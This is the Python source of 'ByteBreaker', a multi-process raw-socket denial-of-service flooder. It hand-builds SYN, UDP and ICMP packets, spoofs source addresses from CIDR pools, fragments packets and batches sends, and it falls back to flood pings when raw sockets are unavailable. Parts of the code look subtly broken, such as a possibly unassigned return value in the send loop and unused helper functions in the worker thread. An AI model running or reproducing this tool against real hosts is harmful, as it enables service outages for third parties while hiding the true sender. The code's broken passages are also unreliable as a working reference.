#!/usr/bin/python3
# -*- coding: utf-8 -*-
# =====================================================================
#  ByteBreaker  —  CLI ONLY
#  Bano Seraf CLI Engine  ·  GODMODE EDITION
#  Author : 34zY
# =====================================================================
#  Multi-process + multi-thread RAW flood engine.
#  sendmmsg batching · L2 AF_PACKET · full header construction ·
#  source spoofing (single/CIDR) · SYN/UDP/ICMP/mix · IP frag ·
#  lock-free stats · auto-heal · auto-tune · never stops.
# =====================================================================
import os, sys, time, socket, struct, signal, re, pathlib, threading
import subprocess, itertools, multiprocessing as mp
import argparse, random, ctypes, ctypes.util, errno

IS_NT    = os.name == 'nt'
IS_LINUX = sys.platform.startswith('linux')
PY_HAS_AF_PACKET = hasattr(socket, 'AF_PACKET')

if IS_NT:
    try:
        ctypes.windll.kernel32.SetConsoleMode(
            ctypes.windll.kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass

if sys.version_info >= (3, 7):
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

# ------------------------------ limits ------------------------------
MAX_THREADS     = 20000
MAX_PROCS       = 64
MAX_TARGETS     = 1000
MAX_FILE_SIZE   = 10 * 1024 * 1024
MIN_PACKET_SIZE = 8
MAX_PACKET_SIZE = 65507
DEFAULT_SIZE    = 1472
DEFAULT_PORT    = 80
DEFAULT_BURST   = 0          # 0 = unlimited, sirf pacing
DEFAULT_BATCH   = 64
MAX_BATCH       = 1024
STATS_INTERVAL  = 1.0
ALLOWED_EXTS    = ['.txt', '.list', '.conf']
SO_BINDTODEVICE = 25
SO_SNDBUFFORCE  = 32
SO_MARK         = 36
MSG_DONTWAIT    = 0x40

TCP_FIN, TCP_SYN, TCP_RST, TCP_PSH = 0x001, 0x002, 0x004, 0x008
TCP_ACK, TCP_URG, TCP_ECE, TCP_CWR = 0x010, 0x020, 0x040, 0x080
PROTO_NUM = {'icmp': 1, 'tcp': 6, 'udp': 17}


class style():
    RED = '\033[31m'; GREEN = '\033[32m'; YELLOW = '\033[33m'
    BLUE = '\033[34m'; MAGENTA = '\033[35m'; CYAN = '\033[36m'
    WHITE = '\033[37m'; RESET = '\033[0m'; BOLD = '\033[1m'
    BLACK = '\033[30m'; UNDERLINE = '\033[4m'


def banner():
    print(style.BOLD + style.CYAN + r'''
  ____       _                       ____
 | __ ) ___ | |__   ___ _ __ _ __ _| __ ) _ __ ___  ___ _ __  ___
 |  _ \/ _ \| '_ \ / _ \ '__| '__| |  _ \| '__/ _ \/ _ \ '_ \/ __|
 | |_) | (_) | | | |  __/ |  | |  | |_) | | | (_) |  __/ | | \__ \
 |____/ \___/|_| |_|\___|_|  |_|  |____/|_|  \___/\___|_| |_|___/
    ''' + style.RESET + style.MAGENTA + r'''
    [ BANO SERAF CLI  ·  GODMODE ENGINE ]
    ''' + style.RESET + style.WHITE + r'''
-------------------------------------------------------------------
  ByteBreaker | RAW MULTI-PROC FLOODER | Github: http://github.com/34zY
-------------------------------------------------------------------''' + style.RESET)


# ------------------------------ ctypes ------------------------------
class _iovec(ctypes.Structure):
    _fields_ = [('iov_base', ctypes.c_void_p), ('iov_len', ctypes.c_size_t)]


class _msghdr(ctypes.Structure):
    _fields_ = [
        ('msg_name', ctypes.c_void_p), ('msg_namelen', ctypes.c_uint32),
        ('_p0', ctypes.c_uint32), ('msg_iov', ctypes.POINTER(_iovec)),
        ('msg_iovlen', ctypes.c_size_t), ('msg_control', ctypes.c_void_p),
        ('msg_controllen', ctypes.c_size_t), ('msg_flags', ctypes.c_int),
        ('_p1', ctypes.c_uint32),
    ]


class _mmsghdr(ctypes.Structure):
    _fields_ = [('msg_hdr', _msghdr), ('msg_len', ctypes.c_uint32),
                ('_p2', ctypes.c_uint32)]


def _load_sendmmsg():
    if not IS_LINUX or ctypes.sizeof(ctypes.c_void_p) != 8:
        return None
    try:
        lib = ctypes.CDLL(ctypes.util.find_library('c') or 'libc.so.6',
                          use_errno=True)
        fn = lib.sendmmsg
        fn.argtypes = [ctypes.c_int, ctypes.POINTER(_mmsghdr),
                       ctypes.c_uint, ctypes.c_int]
        fn.restype = ctypes.c_int
        return fn
    except Exception:
        return None


SENDMMSG = _load_sendmmsg()


# --------------------------- checksums ------------------------------
def _fold(s):
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def _sum_words(b):
    n = len(b) >> 1
    return sum(struct.unpack('!%dH' % n, b[:n * 2])) if n else 0


# --------------------------- validation -----------------------------
def validate_ip(ip):
    if not ip or not isinstance(ip, str):
        return False
    ip = ip.strip()
    if len(ip) > 45:
        return False
    for c in [';', '&', '|', '`', '$', '(', ')', '<', '>', '\\',
              '\n', '\r', '\t', '"', "'", '{', '}']:
        if c in ip:
            return False
    try:
        socket.inet_pton(socket.AF_INET, ip)
        return True
    except OSError:
        return False


def resolve_target(t):
    if not t:
        return None
    t = t.strip()
    if validate_ip(t):
        return t
    if len(t) > 253 or not re.match(r'^[A-Za-z0-9._-]+$', t):
        return None
    try:
        return socket.gethostbyname(t)
    except (socket.gaierror, OSError):
        return None


def validate_int(s, lo, hi):
    if s is None:
        return None
    s = str(s).strip()
    if not re.match(r'^\d+$', s):
        return None
    v = int(s)
    return v if lo <= v <= hi else None


def validate_file_path(p):
    if not p:
        return None
    p = p.strip()
    if len(p) > 4096 or '\x00' in p:
        return None
    try:
        path = pathlib.Path(p).resolve()
    except (OSError, RuntimeError, ValueError):
        return None
    if not path.exists() or not path.is_file():
        return None
    if path.stat().st_size > MAX_FILE_SIZE:
        print(style.RED + "[!]" + style.RESET + " File too large")
        return None
    if path.suffix.lower() not in ALLOWED_EXTS:
        if input(style.YELLOW + "[?]" + style.RESET +
                 " Unusual extension. Continue? (y/n): ").lower() != 'y':
            return None
    return str(path)


def read_target_file(path):
    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        raw = f.read(MAX_FILE_SIZE)
    out = []
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        ip = resolve_target(line)
        if ip and ip not in out:
            out.append(ip)
        if len(out) >= MAX_TARGETS:
            break
    return out


# ---------------------------- src pool ------------------------------
def expand_cidr(spec):
    """'10.0.0.0/24' -> 4-byte packed list (cap 65536)."""
    if '/' not in spec:
        if not validate_ip(spec):
            return []
        return [socket.inet_aton(spec)]
    net, _, bits = spec.partition('/')
    if not validate_ip(net):
        return []
    try:
        bits = int(bits)
    except ValueError:
        return []
    if not 0 <= bits <= 32:
        return []
    base = struct.unpack('!I', socket.inet_aton(net))[0]
    mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF if bits else 0
    start = base & mask
    count = 1 << (32 - bits)
    count = min(count, 65536)
    return [struct.pack('!I', (start + i) & 0xFFFFFFFF) for i in range(count)]


def load_src_pool(cfg):
    out = []
    for spec in cfg.get('src_range') or []:
        out.extend(expand_cidr(spec))
    fp = cfg.get('src_file')
    if fp:
        try:
            with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f.read(MAX_FILE_SIZE).splitlines():
                    line = line.strip()
                    if line and not line.startswith('#'):
                        out.extend(expand_cidr(line))
        except OSError:
            pass
    if len(out) > 1 << 20:
        out = random.sample(out, 1 << 20)
    random.shuffle(out)
    return out


# ------------------------- socket factory ---------------------------
def _local_ip_for(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    except OSError:
        return '0.0.0.0'
    finally:
        s.close()


def _iface_mac(ifname):
    try:
        import fcntl
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            info = fcntl.ioctl(s.fileno(), 0x8927,
                               struct.pack('256s', ifname[:15].encode()))
            return info[18:24]
        finally:
            s.close()
    except Exception:
        return None


def _read_arp(ip):
    try:
        with open('/proc/net/arp') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p and p[0] == ip and p[3] != '00:00:00:00:00:00':
                    return bytes(int(x, 16) for x in p[3].split(':'))
    except OSError:
        pass
    return None


def _gateway(ifname):
    try:
        with open('/proc/net/route') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) > 2 and p[0] == ifname and p[1] == '00000000':
                    return socket.inet_ntoa(struct.pack('<I', int(p[2], 16)))
    except OSError:
        pass
    return None


def _resolve_mac(ifname, dst):
    mac = _read_arp(dst)
    if mac:
        return mac
    gw = _gateway(ifname)
    if gw:
        mac = _read_arp(gw)
        if mac:
            return mac
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.sendto(b'\0', (dst, 9))
    except OSError:
        pass
    finally:
        s.close()
    time.sleep(0.35)
    return _read_arp(dst) or _read_arp(gw or '')


def _tune_sock(s, sndbuf, iface, mark):
    if sndbuf:
        for opt in ((SO_SNDBUFFORCE if IS_LINUX else None), socket.SO_SNDBUF):
            if opt is None:
                continue
            try:
                s.setsockopt(socket.SOL_SOCKET, opt, sndbuf)
                break
            except OSError:
                continue
    if iface and not IS_NT:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_BINDTODEVICE, iface.encode())
        except OSError:
            pass
    if mark and IS_LINUX:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_MARK, mark)
        except OSError:
            pass


def make_sock(cfg, dst):
    """Returns (socket, mode). Ladder: l2 -> hdrincl -> raw -> ping."""
    mode = cfg['mode']
    sndbuf, iface, mark = cfg['sndbuf'], cfg['iface'], cfg['mark']
    if mode in ('l2', 'auto') and IS_LINUX and PY_HAS_AF_PACKET and cfg.get('l2ok'):
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            s.bind((iface, 0))
            _tune_sock(s, sndbuf, None, mark)
            s.connect((dst, 0))
            return s, 'l2'
        except OSError:
            pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, PROTO_NUM[cfg['kind']])
        if not cfg['no_hdrincl']:
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        _tune_sock(s, sndbuf, iface, mark)
        s.connect((dst, 0))
        return s, ('raw' if cfg['no_hdrincl'] else 'hdrincl')
    except OSError:
        return None, 'ping'


# ---------------------------- frames --------------------------------
def _l4(kind, l4len, port, flags, topts):
    """returns (bytearray, offsets, static_sum_without_src_and_varying)"""
    b = bytearray(l4len)
    if kind == 'icmp':
        b[0] = 8
        b[8:] = os.urandom(max(0, l4len - 8))
        return b, {'csum': 2, 'id2': 4, 'seq2': 6}, _sum_words(bytes(b))
    if kind == 'udp':
        b[2:4] = struct.pack('!H', port)
        b[4:6] = struct.pack('!H', l4len)
        b[8:] = os.urandom(max(0, l4len - 8))
        return b, {'csum': 6, 'sport': 0}, _sum_words(bytes(b))
    # tcp
    b[2:4] = struct.pack('!H', port)
    doff = 5 + (len(topts) // 4)
    b[12] = (doff << 4) | ((flags >> 8) & 0x0F)
    b[13] = flags & 0xFF
    b[14:16] = struct.pack('!H', 0xFFFF)
    if topts:
        b[20:20 + len(topts)] = topts
    b[20 + len(topts):] = os.urandom(max(0, l4len - 20 - len(topts)))
    return b, {'csum': 16, 'sport': 0, 'seq4': 4}, _sum_words(bytes(b))


def build_slot(cfg, dst, kind, l4len, frag_i, nfrag, base, l2hdr):
    """One wire frame slot. base = L3 offset in buffer."""
    topts = cfg['topts'] if kind == 'tcp' else b''
    l4, off, l4static = _l4(kind, l4len, cfg['port'], cfg['flags'], topts)
    if kind != 'icmp':
        l4static += _sum_words(struct.pack('!4sBBH', dst, 0, PROTO_NUM[kind], l4len))

    flags_frag = 0
    foff = 0
    if nfrag > 1:
        flags_frag = 0x2000 if frag_i < nfrag - 1 else 0x0000
        foff = (frag_i * l4len) // 8

    tot = 20 + l4len
    ip = bytearray(struct.pack('!BBHHHBBH4s4s', 0x45, cfg['tos'], tot, 0,
                               flags_frag | foff, cfg['ttl'], PROTO_NUM[kind],
                               0, b'\0\0\0\0', dst))
    ips = _sum_words(bytes(ip))

    buf = bytearray(base + 20 + l4len)
    if base:
        buf[:base] = l2hdr
    buf[base:base + 20] = ip
    buf[base + 20:] = l4

    lay = {k: base + 20 + v for k, v in off.items()}
    lay['ip_id'] = base + 4
    lay['ip_csum'] = base + 10
    lay['ip_src'] = base + 12
    return {'buf': buf, 'kind': kind, 'lay': lay, 'ips': ips,
            'l4s': l4static, 'len': len(buf)}


def build_slots(cfg, dst, nslots):
    base = 14 if cfg['l2ok'] and cfg['mode'] in ('l2', 'auto') else 0
    l2hdr = b''
    if base:
        mac = cfg['mac']
        l2hdr = mac + cfg['src_mac'] + b'\x08\x00'
    nfrag = cfg['nfrag']
    kinds = cfg['mix']
    slots = []
    for i in range(nslots):
        kind = kinds[i % len(kinds)]
        l4len = cfg['sizes'][kind]
        slots.append(build_slot(cfg, dst, kind, l4len, i % nfrag, nfrag,
                                base, l2hdr))
    return slots


# ------------------------------ sender ------------------------------
def _hot(sock, ctx, stop, batch):
    bufs, iovs, msgs = ctx['bufs'], ctx['iovs'], ctx['msgs']
    lay, ips, l4s, srcs = ctx['lay'], ctx['ips'], ctx['l4s'], ctx['srcs']
    spoof, nfrag, csum_on = ctx['spoof'], ctx['nfrag'], ctx['csum_on']
    sendmmsg, fd, pack = ctx['sendmmsg'], sock.fileno(), struct.pack_into
    ns = len(srcs)
    ipid = random.getrandbits(16)
    si = random.randrange(ns) if ns else 0
    sport = random.getrandbits(16)
    seq = random.getrandbits(32)
    sent = 0
    steps = range(batch)
    while not stop.is_set():
        for i in steps:
            b = bufs[i]; o = lay[i]
            if nfrag == 1 or i % nfrag == 0:
                ipid = (ipid + 1) & 0xFFFF
            if spoof:
                si += 1
                if si >= ns:
                    si = 0
                s = srcs[si]
                pack('!4s', b, o['ip_src'], s)
                s1 = (s[0] << 8) | s[1]
                s2 = (s[2] << 8) | s[3]
            else:
                s1 = ctx['s1']; s2 = ctx['s2']
            pack('!H', b, o['ip_id'], ipid)
            pack('!H', b, o['ip_csum'], _fold(ips[i] + ipid + s1 + s2))
            if 'sport' in o:
                sport = (sport + 0x1F) & 0xFFFF
                pack('!H', b, o['sport'], sport)
            if 'seq4' in o:
                seq = (seq + 0x7A69) & 0xFFFFFFFF
                pack('!I', b, o['seq4'], seq)
                if csum_on:
                    pack('!H', b, o['csum'],
                         _fold(l4s[i] + s1 + s2 + sport +
                               (seq >> 16) + (seq & 0xFFFF)) or 0xFFFF)
            elif 'id2' in o:
                pack('!H', b, o['id2'], sport & 0xFFFF)
                pack('!H', b, o['seq2'], seq & 0xFFFF)
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + (sport & 0xFFFF) + (seq & 0xFFFF)) or 0xFFFF)
            elif csum_on:
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + s1 + s2 + sport) or 0xFFFF)

        if sendmmsg:
            for i in steps:
                msgs[i].msg_len = ctx['lens'][i]
            r = sendmmsg(fd, msgs, batch, MSG_DONTWAIT)
        else:
            r = 0
            for i in steps:
                try:
                    r += sock.send(bufs[i])
                except OSError as e:
                    if e.errno in (errno.EAGAIN, errno.ENOBUFS):
                        break
                    raise
        if r > 0:
            sent += r
            if r < batch and ctx['pps']:
                time.sleep(0)
        elif r < 0:
            e = ctypes.get_errno()
            if e in (errno.EAGAIN, errno.ENOBUFS):
                time.sleep(0.0004)
            elif e in (errno.EINTR,):
                pass
            elif e in (errno.EBADF, errno.ENOTSOCK):
                raise OSError(e, 'dead')
            else:
                time.sleep(0.0004)
        return_sent = sent
    return return_sent


def _pinger(ip, size, stop, bump):
    count = "1000"
    while not stop.is_set():
        cmd = (["ping", "-n", count, "-l", str(size), "-w", "1000", ip]
               if IS_NT else
               ["ping", "-f", "-s", str(size), "-c", count, "-i", "0.2", ip])
        try:
            p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL, close_fds=True)
        except (OSError, subprocess.SubprocessError):
            time.sleep(0.25)
            continue
        while not stop.is_set() and p.poll() is None:
            time.sleep(0.05)
        try:
            p.terminate(); p.wait(timeout=1)
        except (subprocess.TimeoutExpired, OSError):
            try:
                p.kill()
            except OSError:
                pass
        bump(count if not IS_NT else count)


# ---------------------------- worker --------------------------------
def worker_main(cfg, stop_mp, shared, widx):
    stop = threading.Event()
    tids = cfg['threads'] * len(cfg['targets'])
    base_slot = widx * tids

    def watch():
        while not stop_mp.is_set():
            time.sleep(0.2)
        stop.set()

    threading.Thread(target=watch, daemon=True).start()

    if cfg['pin'] and hasattr(os, 'sched_setaffinity'):
        try:
            os.sched_setaffinity(0, {widx % (os.cpu_count() or 1)})
        except OSError:
            pass

    if cfg['nice']:
        try:
            os.nice(cfg['nice'])
        except OSError:
            pass

    threads = []
    for ti, ip in enumerate(cfg['targets']):
        for k in range(cfg['threads']):
            tid = base_slot + ti * cfg['threads'] + k
            t = threading.Thread(target=_worker_thread,
                                 args=(cfg, ip, stop, shared, tid),
                                 daemon=True)
            threads.append(t)
            t.start()
    for t in threads:
        t.join()


def _worker_thread(cfg, ip, stop, shared, tid):
    pps = cfg['pps_per_thread']
    slot = [0]
    last = time.time()

    def bump(n):
        slot[0] += n
        now = time.time()
        if now - last >= 0.2:
            shared[tid] = shared[tid] + slot[0]
            slot[0] = 0
            last_now[0] = now

    last_now = [last]
    slot = [0]

    def bump2(n):
        slot[0] += n

    try:
        s, mode = make_sock(cfg, ip)
    except Exception:
        s, mode = None, 'ping'

    if s is None:
        while not stop.is_set():
            cmd = (["ping", "-n", "200", "-l", str(cfg['sizes'][cfg['mix'][0]]),
                    "-w", "1000", ip] if IS_NT else
                   ["ping", "-f", "-s", str(cfg['sizes'][cfg['mix'][0]]),
                    "-c", "200", "-i", "0.2", ip])
            try:
                p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                     stderr=subprocess.DEVNULL, close_fds=True)
            except (OSError, subprocess.SubprocessError):
                time.sleep(0.25)
                continue
            while not stop.is_set() and p.poll() is None:
                time.sleep(0.05)
            try:
                p.terminate(); p.wait(timeout=1)
            except (subprocess.TimeoutExpired, OSError):
                try:
                    p.kill()
                except OSError:
                    pass
            shared[tid] = shared[tid] + 200
        return

    cfg = dict(cfg)
    if mode != 'l2':
        cfg['l2ok'] = False
    batch = cfg['batch']
    nslots = max(batch, cfg['pool'])
    slots = build_slots(cfg, ip, nslots)

    bufs = [sl['buf'] for sl in slots[:batch]]
    views = [(ctypes.c_char * len(b)).from_buffer(b) for b in bufs]
    lens = [sl['len'] for sl in slots[:batch]]
    lay = [sl['lay'] for sl in slots[:batch]]
    ips = [sl['ips'] for sl in slots[:batch]]
    l4s = [sl['l4s'] for sl in slots[:batch]]
    kinds = [sl['kind'] for sl in slots[:batch]]

    iovs = (_iovec * batch)()
    msgs = (_mmsghdr * batch)()
    for i in range(batch):
        iovs[i].iov_base = ctypes.addressof(views[i])
        iovs[i].iov_len = lens[i]
        msgs[i].msg_hdr.msg_iov = ctypes.cast(
            ctypes.byref(iovs) + i * ctypes.sizeof(_iovec),
            ctypes.POINTER(_iovec))
        msgs[i].msg_hdr.msg_iovlen = 1
        msgs[i].msg_len = lens[i]

    srcs = cfg['srcs']
    if srcs:
        s1s = [(x[0] << 8) | x[1] for x in srcs]
        s2s = [(x[2] << 8) | x[3] for x in srcs]
        cfg['s1'], cfg['s2'] = s1s[0], s2s[0]
    else:
        loc = socket.inet_aton(_local_ip_for(ip))
        cfg['s1'] = (loc[0] << 8) | loc[1]
        cfg['s2'] = (loc[2] << 8) | loc[3]
        for b, sl in zip(bufs, slots):
            b[sl['lay']['ip_src']:sl['lay']['ip_src'] + 4] = loc

    ctx = {'bufs': bufs, 'iovs': iovs, 'msgs': msgs, 'lay': lay,
           'ips': ips, 'l4s': l4s, 'lens': lens, 'srcs': srcs,
           'spoof': bool(srcs), 'nfrag': cfg['nfrag'],
           'csum_on': cfg['csum'], 'sendmmsg': SENDMMSG, 'pps': pps,
           's1': cfg['s1'], 's2': cfg['s2']}

    total = 0
    start = time.time()
    while not stop.is_set():
        try:
            n = _hot(s, ctx, stop, batch)
        except OSError:
            try:
                s.close()
            except OSError:
                pass
            time.sleep(0.01)
            try:
                s, _m = make_sock(cfg, ip)
                if s is None:
                    raise OSError
                if _m != 'l2':
                    pass
            except Exception:
                time.sleep(0.2)
                continue
            continue
        total += n
        shared[tid] = shared[tid] + n
        if pps:
            drift = total / pps - (time.time() - start)
            if drift > 0:
                time.sleep(drift)
    try:
        s.close()
    except OSError:
        pass
